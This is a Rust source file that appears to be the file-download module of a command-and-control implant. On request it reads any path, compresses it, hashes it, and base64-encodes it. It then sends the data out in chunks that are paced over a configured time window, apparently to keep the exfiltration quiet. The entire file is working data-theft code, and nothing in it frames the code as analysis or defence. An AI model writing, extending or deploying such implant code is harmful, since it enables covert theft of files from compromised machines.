//! Download worker: reads and compresses a file in throttled blocks, then
//! ships the compressed bytes in chunks spread over the configured window.

use std::sync::Arc;

use c2_download::DownloadParams;
use c2_protocol::b64_encode;
use serde_json::{json, Value};

use crate::Runtime;

fn fail(rt: &Runtime, id: u64, error: &str) {
    rt.outbox
        .enqueue(json!({ "type": "dl-error", "id": id, "error": error }).to_string());
}

pub(crate) async fn handle(rt: Arc<Runtime>, request: Value) {
    let Some(id) = request.get("id").and_then(Value::as_u64) else {
        return;
    };
    let Some(path) = request
        .get("path")
        .and_then(Value::as_str)
        .map(str::to_string)
    else {
        fail(&rt, id, "path-required");
        return;
    };
    let mut params = DownloadParams::from_value(&request);
    params.chunk_size = params
        .chunk_size
        .min(rt.download_cap.load(std::sync::atomic::Ordering::SeqCst))
        .max(16);

    let prepared = tokio::task::spawn_blocking(move || {
        c2_download::prepare(std::path::Path::new(&path), &params)
    })
    .await;
    let prepared = match prepared {
        Ok(Ok(value)) => value,
        Ok(Err(error)) => {
            fail(&rt, id, &format!("read: {error}"));
            return;
        }
        Err(error) => {
            fail(&rt, id, &format!("prepare: {error}"));
            return;
        }
    };

    let chunks = prepared.compressed.len().div_ceil(params.chunk_size);
    let begin = json!({
        "type": "dl-begin",
        "id": id,
        "name": prepared.name,
        "size": prepared.original_size,
        "compressed": prepared.compressed.len(),
        "sha256": prepared.sha256,
        "chunks": chunks,
    });
    rt.outbox.enqueue(begin.to_string());

    let delay = params.chunk_delay(chunks);
    for (seq, chunk) in prepared.compressed.chunks(params.chunk_size).enumerate() {
        // The first chunk goes out immediately; the window only shapes the
        // gaps between chunks.
        if seq > 0 && !delay.is_zero() {
            tokio::time::sleep(delay).await;
        }
        let frame = json!({
            "type": "dl-chunk",
            "id": id,
            "seq": seq,
            "data": b64_encode(chunk),
        });
        rt.outbox.enqueue(frame.to_string());
    }
    rt.outbox
        .enqueue(json!({ "type": "dl-end", "id": id }).to_string());
}
